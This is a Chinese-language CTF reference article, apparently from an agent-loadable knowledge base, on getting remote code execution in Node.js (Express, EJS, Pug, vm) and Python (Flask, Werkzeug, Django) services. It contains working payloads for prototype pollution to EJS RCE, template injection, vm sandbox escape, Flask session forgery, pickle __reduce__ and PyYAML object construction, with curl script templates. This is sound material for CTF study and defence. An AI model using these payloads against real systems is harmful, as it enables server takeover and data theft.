---
title: CTF Web - Node 与 Python 服务端 RCE
categories: ["web"]
topics:
  - Node.js
  - prototype pollution
  - EJS
  - Pug
  - Flask
  - Werkzeug
  - Django
  - pickle
  - PyYAML
signals:
  - express
  - ejs
  - pug
  - prototype pollution
  - flask
  - werkzeug
  - django
  - pickle
  - yaml
load_when: 题目是 Express/Node 或 Flask/Django 服务，存在原型污染、模板渲染、调试控制台、pickle/YAML 反序列化，需要 RCE 或读文件。
---

# CTF Web - Node 与 Python 服务端 RCE

> **适用版本**: Node 18–22，Express 4.18–5.x，EJS 3.1，Pug 3.0，Flask 2.3–3.1，Django 4.2–5.1，PyYAML 5–6
> **最后更新**: 2026-11-28
> **覆盖**: Node 原型污染→RCE、EJS/Pug 模板注入、vm 沙箱逃逸、Flask session/Werkzeug PIN、Django 模板/SQL、pickle/PyYAML
> **参考**: HackTricks, PortSwigger, Flask/Werkzeug 文档, Python pickle 文档, nodejsscan

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [Node 原型链污染](#node-原型链污染)
  - [原型污染到 RCE](#原型污染到-rce)
  - [EJS/Pug 模板注入](#ejspug-模板注入)
  - [Node 沙箱与 vm](#node-沙箱与-vm)
  - [Flask session 伪造](#flask-session-伪造)
  - [Werkzeug 调试控制台](#werkzeug-调试控制台)
  - [Django 常见面](#django-常见面)
  - [pickle 与 PyYAML](#pickle-与-pyyaml)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

Node/Python 服务的 RCE 通常不是“内存破坏”，而是“把数据变成代码”：原型污染改配置、模板注入执行表达式、反序列化还原对象、调试控制台直接执行。

五分钟内做完：

1. 指纹：`X-Powered-By: Express`、`Server: Werkzeug`、Django 报错页、`csrftoken` Cookie。
2. 找 JSON 合并接口（`/api/merge`、`/settings`）测 `__proto__`。
3. 找模板渲染参数（`?name=`、`?template=`）测 `${7*7}`/`<%= 7*7 %>`。
4. 找调试入口：`/console`（Werkzeug）、`/debug`。
5. 找反序列化：Cookie、上传文件、`pickle.loads`、`yaml.load`。

| 现象 | 推断 | 下一步 |
|---|---|---|
| Express + JSON 接口 | 原型污染可能 | 试 `{"__proto__":{"x":1}}` |
| `X-Powered-By: Express` | Node | 查 EJS/Pug |
| `<%= %>` 报错 | EJS | 注入 JS |
| `Server: Werkzeug` | Flask | 试 `/console` |
| Flask session Cookie | 签名可伪造 | 找 SECRET_KEY |
| Django 报错含 `TemplateSyntaxError` | 模板注入 | 试 `{{7*7}}` |
| 上传 `.pkl`/`.yaml` | 反序列化 | 构造 pickle |

## 核心知识点

### Node 原型链污染

JS 对象都继承 `Object.prototype`。当库做“深合并”时，`__proto__` 键会污染全局原型：

```javascript
merge({}, JSON.parse('{"__proto__":{"polluted":"yes"}}'));
console.log({}.polluted);   // yes
```

常见入口：

- `lodash.merge`/`defaultsDeep`（老版本）；
- `Object.assign` 不递归，但自定义 merge 会；
- `qs` 解析 `a[__proto__][x]=1`；
- Express 的 `body-parser` + 应用层 merge。

检测：提交后请求其他接口看是否多出属性；用 `{"constructor":{"prototype":{...}}}` 变体。

### 原型污染到 RCE

污染本身不是 RCE，要找到“被污染属性影响代码执行”的 gadget：

| gadget | 污染键 | 效果 |
|---|---|---|
| `child_process.exec` | `shell`/`env` | 改命令/环境 |
| `ejs` | `outputFunctionName`/`client` | 模板编译注入代码 |
| `pug` | `compileDebug`/`self` | 代码生成 |
| `require` | `main`/`paths` | 加载恶意模块 |
| `nodemailer` | `sendmail`/`args` | 命令注入 |
| `express` | `view options` | 模板引擎参数 |

EJS 经典链：

```json
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}
```

然后触发任意 `res.render`，EJS 编译时把 `outputFunctionName` 拼进函数体，执行命令。

### EJS/Pug 模板注入

EJS：

```ejs
<%= 7*7 %>                 → 49
<%= process.mainModule.require('child_process').execSync('id') %>
```

Pug：

```pug
#{7*7}
- var x = process.mainModule.require('child_process').execSync('id')
```

识别：错误页暴露模板语法；参数被 `res.render('tpl', {name: req.query.name})` 直接使用。

### Node 沙箱与 vm

`vm.runInNewContext(code, sandbox)` 不是安全边界。逃逸常用：

```javascript
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')
```

或通过 `sandbox.constructor.constructor` 拿到 Function，再取 `process`。`vm2` 历史漏洞更多（CVE-2023-37466 等），CTF 里见到 vm2 先查版本。

### Flask session 伪造

Flask 的 session 是签名 Cookie（`itsdangerous`）。拿到 `SECRET_KEY` 后可伪造任意 session：

```python
from flask.sessions import SecureCookieSessionInterface
# 或 flask-unsign --sign --cookie "{'admin': True}" --secret 'key'
```

`SECRET_KEY` 来源：源码泄露、`/console`、环境变量、弱口令爆破（`flask-unsign --unsign --wordlist`）。

### Werkzeug 调试控制台

开启 `debug=True` 时，`/console` 提供交互式 Python，需要 PIN。PIN 由机器信息派生：

```
pin = hash(machine_id + cgroup + mac + ...)
```

获取途径：报错页泄露路径、`/console` 提示、读 `/etc/machine-id`、`uuid.getnode()`。有任意文件读时可直接算 PIN（公开脚本 `werkzeug-pin-exploit`）。

拿到 console 就是任意 Python 执行。

### Django 常见面

- **模板注入**：Django 模板默认不能调用任意函数，但 `{{ }}` 可用于信息泄露（`settings`、`DEBUG`）；配 `ssti` 时看 `{% debug %}`。
- **SQL 注入**：`raw()`/`extra()`/字符串拼接。
- **文件上传**：`MEDIA_ROOT` 可访问 + 可执行类型。
- **SECRET_KEY 泄露**：伪造签名、重置密码。
- **DEBUG=True**：报错页泄露配置/SQL。

### pickle 与 PyYAML

**pickle**：反序列化即执行，构造 `__reduce__`：

```python
import pickle, os
class E:
    def __reduce__(self):
        return (os.system, ('id',))
pickle.dumps(E())
```

入口：上传 `.pkl`、Cookie、缓存、Celery 任务。

**PyYAML**：`yaml.load`（非 safe_load）可构造任意对象：

```yaml
!!python/object/apply:os.system ["id"]
```

PyYAML 5.1+ 默认 `safe_load`，但 `FullLoader` 仍可能被利用；`yaml.unsafe_load` 直接执行。

## 攻击链与解题流程

### Step 1：指纹

响应头、报错页、Cookie、静态路径；确认 Node/Flask/Django 与版本。

### Step 2：找数据入口

JSON 合并、模板参数、上传、Cookie、查询参数。

### Step 3：验证污染/注入

原型污染用“其他接口是否受影响”验证；模板注入用算术表达式验证；反序列化用 DNS/回显验证。

### Step 4：找 gadget

原型污染→EJS/child_process；模板→直接执行；Flask→伪造 session 拿 admin；Werkzeug→算 PIN。

### Step 5：执行与回显

`execSync` 输出拼进响应；Python 用 `os.popen().read()`；无回显就写文件/反连。

### Step 6：验证

本地同版本复现；远程注意 WAF 与编码。

## 常见变体与绕过

- **原型污染过滤**：`__proto__` 被禁时用 `constructor.prototype`。
- **EJS 新版本**：`outputFunctionName` 被修，改用 `client`/`escapeFunction`。
- **Flask session 压缩**：大 payload 被压缩，注意 `itsdangerous` 的 zlib。
- **Werkzeug PIN 计算**：容器内 `machine-id` 不同，需读文件。
- **pickle 过滤**：禁用 `__reduce__` 时找 `persistent_id`。
- **YAML 安全加载**：找 `unsafe_load` 或 `FullLoader` gadget。

## 工具与脚本模板

```bash
# 1. 原型污染探测
curl -s -X POST http://target/api/merge -H 'Content-Type: application/json' \
  -d '{"__proto__":{"polluted":"yes"}}'
curl -s http://target/api/check

# 2. EJS 注入
curl 'http://target/?name=<%=7*7%>'

# 3. Flask 爆破/伪造
flask-unsign --unsign --cookie 'session=...' --wordlist keys.txt
flask-unsign --sign --cookie "{'admin': True}" --secret 'SECRET'
```

```javascript
// 4. 原型污染 → RCE
const payload = {"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('cat /flag');s"}};
```

```python
# 5. pickle payload
import pickle, os, base64
class E:
    def __reduce__(self):
        return (os.system, ('cat /flag',))
print(base64.b64encode(pickle.dumps(E())).decode())
```

```yaml
# 6. PyYAML
!!python/object/apply:subprocess.check_output [["cat","/flag"]]
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| 原型污染无效果 | 库版本已修/未递归 | 换 gadget/入口 |
| EJS 注入报错 | 语法/转义 | 用 `<%- %>` 或闭合 |
| Flask 签名失败 | key 错/时间戳 | 用 flask-unsign 重签 |
| `/console` 403 | PIN 错 | 读机器信息重算 |
| pickle 无回显 | 输出未返回 | 写文件/反连 |
| YAML 不执行 | safe_load | 找 unsafe 入口 |

验证：每步用可观察副作用（属性出现、算术结果、文件写入）确认。

## 进阶方向

- 原型污染 gadget 自动化挖掘。
- Node vm/vm2 沙箱逃逸新链。
- Flask session 压缩与签名细节。
- Django 模板/ORM 注入。
- 与反序列化链组合（`knowledge/web-deserialization.md`、`knowledge/web-ssti.md`）。

## 参考来源

- [HackTricks 反序列化](https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html) — 访问于 2026-11-28
- [PortSwigger 反序列化](https://portswigger.net/web-security/deserialization) — 访问于 2026-11-28
- [Python pickle 文档](https://docs.python.org/3/library/pickle.html) — 访问于 2026-11-28
- [Flask 文档](https://flask.palletsprojects.com/) — 访问于 2026-11-28
- [Werkzeug 文档](https://werkzeug.palletsprojects.com/) — 访问于 2026-11-28
- [nodejsscan](https://github.com/ajinabraham/nodejsscan) — 访问于 2026-11-28
- [lodash](https://github.com/lodash/lodash) — 访问于 2026-11-28
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) — 访问于 2026-11-28
